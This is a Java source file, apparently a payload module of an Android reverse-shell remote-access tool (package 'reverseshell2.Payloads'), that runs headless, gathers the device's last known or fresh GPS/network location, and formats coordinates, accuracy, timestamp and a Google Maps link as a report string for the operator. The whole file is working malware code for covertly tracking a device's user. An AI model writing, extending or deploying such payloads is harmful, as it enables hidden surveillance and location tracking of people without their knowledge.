package com.example.reverseshell2.Payloads;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Looper;
import android.util.Log;

import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;

import static android.content.Context.LOCATION_SERVICE;

/**
 * Localisation compatible mode headless (service sans Activity).
 * Utilise le dernier point connu puis tente une position fraiche GPS/reseau
 * avec un timeout court. Aucune dependance a Activity.runOnUiThread.
 */
public class locationManager {
    private static final String TAG = "locationManagerClass";
    // [FIX] 15 s pour laisser au GPS le temps d'accrocher un point reel ;
    // un dernier point connu n'est reutilise que s'il est tres recent, sinon
    // on tente toujours une position fraiche avant de se rabattre dessus.
    private static final long FRESH_FIX_TIMEOUT_MS = 15000;
    private static final long RECENT_FIX_MAX_AGE_MS = 60000;

    Context context;
    Activity activity;
    LocationManager mLocationManager;

    public locationManager(Context context, Activity activity) {
        this.context = context;
        this.activity = activity;
    }

    public String getLocation() {
        if (context == null) {
            return "Localisation indisponible : contexte absent.";
        }
        boolean fine = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_FINE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;
        boolean coarse = ContextCompat.checkSelfPermission(context, Manifest.permission.ACCESS_COARSE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;
        if (!fine && !coarse) {
            return "Localisation refusee : permission ACCESS_FINE_LOCATION / ACCESS_COARSE_LOCATION non accordee.";
        }

        mLocationManager = (LocationManager) context.getSystemService(LOCATION_SERVICE);
        if (mLocationManager == null) {
            return "Service de localisation indisponible sur l'appareil.";
        }

        boolean locationEnabled = true;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            try {
                locationEnabled = mLocationManager.isLocationEnabled();
            } catch (Throwable ignored) {
            }
        }

        Location last = bestLastKnown();
        if (last != null && isRecent(last)) {
            return formatLocation(last, "dernier point connu recent");
        }
        if (!locationEnabled) {
            if (last != null) {
                return formatLocation(last, "localisation desactivee - dernier point connu");
            }
            return "Localisation desactivee sur l'appareil : activez la localisation "
                    + "dans les parametres Android puis relancez getLocation.\n"
                    + "(" + enabledProviders() + ")";
        }

        Location fresh = requestFreshFix(FRESH_FIX_TIMEOUT_MS);
        if (fresh != null) {
            return formatLocation(fresh, "position fraiche");
        }
        if (last != null) {
            return formatLocation(last, "dernier point connu (ancien, position fraiche indisponible)");
        }

        return "Position indisponible : aucun point GPS/reseau obtenu en "
                + (FRESH_FIX_TIMEOUT_MS / 1000) + " s. Verifiez que la localisation est "
                + "activee et a ciel ouvert (" + enabledProviders() + ").";
    }

    private static boolean isRecent(Location loc) {
        if (loc == null || loc.getTime() <= 0) {
            return false;
        }
        return System.currentTimeMillis() - loc.getTime() <= RECENT_FIX_MAX_AGE_MS;
    }

    private Location bestLastKnown() {
        Location best = null;
        String[] providers = new String[]{
                LocationManager.GPS_PROVIDER,
                LocationManager.NETWORK_PROVIDER,
                LocationManager.PASSIVE_PROVIDER
        };
        for (String provider : providers) {
            try {
                if (!mLocationManager.isProviderEnabled(provider)) {
                    continue;
                }
                Location loc = mLocationManager.getLastKnownLocation(provider);
                if (loc != null && isBetter(loc, best)) {
                    best = loc;
                }
            } catch (SecurityException se) {
                Log.w(TAG, "Permission localisation refusee pour " + provider);
            } catch (Exception e) {
                Log.w(TAG, "getLastKnownLocation(" + provider + ") : " + e.getMessage());
            }
        }
        return best;
    }

    private static boolean isBetter(Location candidate, Location current) {
        if (current == null) {
            return true;
        }
        long dt = candidate.getTime() - current.getTime();
        if (dt > 60_000L) {
            return true;
        }
        if (dt < -60_000L) {
            return false;
        }
        if (candidate.hasAccuracy() && current.hasAccuracy()) {
            return candidate.getAccuracy() < current.getAccuracy();
        }
        return dt > 0;
    }

    private Location requestFreshFix(long timeoutMs) {
        final AtomicReference<Location> found = new AtomicReference<>();
        final CountDownLatch latch = new CountDownLatch(1);
        final List<LocationListener> listeners = new ArrayList<>();
        final List<String> providers = new ArrayList<>();

        try {
            if (mLocationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                providers.add(LocationManager.GPS_PROVIDER);
            }
            if (mLocationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                providers.add(LocationManager.NETWORK_PROVIDER);
            }
        } catch (Exception e) {
            Log.w(TAG, "Providers indisponibles : " + e.getMessage());
        }
        if (providers.isEmpty()) {
            return null;
        }

        for (final String provider : providers) {
            LocationListener listener = new LocationListener() {
                @Override
                public void onLocationChanged(Location location) {
                    if (location != null && found.compareAndSet(null, location)) {
                        latch.countDown();
                    }
                }

                @Override
                public void onStatusChanged(String s, int i, Bundle bundle) {
                }

                @Override
                public void onProviderEnabled(String s) {
                }

                @Override
                public void onProviderDisabled(String s) {
                }
            };
            try {
                mLocationManager.requestSingleUpdate(provider, listener, Looper.getMainLooper());
                listeners.add(listener);
            } catch (SecurityException se) {
                Log.w(TAG, "Permission refusee pour " + provider);
            } catch (Exception e) {
                Log.w(TAG, "requestSingleUpdate(" + provider + ") : " + e.getMessage());
            }
        }
        if (listeners.isEmpty()) {
            return null;
        }

        try {
            latch.await(timeoutMs, TimeUnit.MILLISECONDS);
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        } finally {
            for (LocationListener listener : listeners) {
                try {
                    mLocationManager.removeUpdates(listener);
                } catch (Exception ignored) {
                }
            }
        }
        return found.get();
    }

    private String enabledProviders() {
        try {
            List<String> enabled = mLocationManager.getProviders(true);
            if (enabled == null || enabled.isEmpty()) {
                return "aucun fournisseur actif";
            }
            return "fournisseurs actifs: " + android.text.TextUtils.join(", ", enabled);
        } catch (Exception e) {
            return "fournisseurs inconnus";
        }
    }

    private static String formatLocation(Location loc, String source) {
        String provider = loc.getProvider() == null ? "?" : loc.getProvider();
        StringBuilder sb = new StringBuilder();
        sb.append("Localisation (").append(source).append(")\n");
        sb.append("Latitude : ").append(loc.getLatitude()).append("\n");
        sb.append("Longitude : ").append(loc.getLongitude()).append("\n");
        if (loc.hasAccuracy()) {
            sb.append("Precision : ").append(Math.round(loc.getAccuracy())).append(" m\n");
        }
        long ageSec = Math.max(0L, (System.currentTimeMillis() - loc.getTime()) / 1000L);
        sb.append("Age du point : ").append(ageSec).append(" s\n");
        sb.append("Fournisseur : ").append(provider).append("\n");
        sb.append("Horodatage : ").append(new Date(loc.getTime())).append("\n");
        sb.append("Carte : https://www.google.com/maps?q=")
                .append(loc.getLatitude()).append(",").append(loc.getLongitude());
        return sb.toString();
    }
}
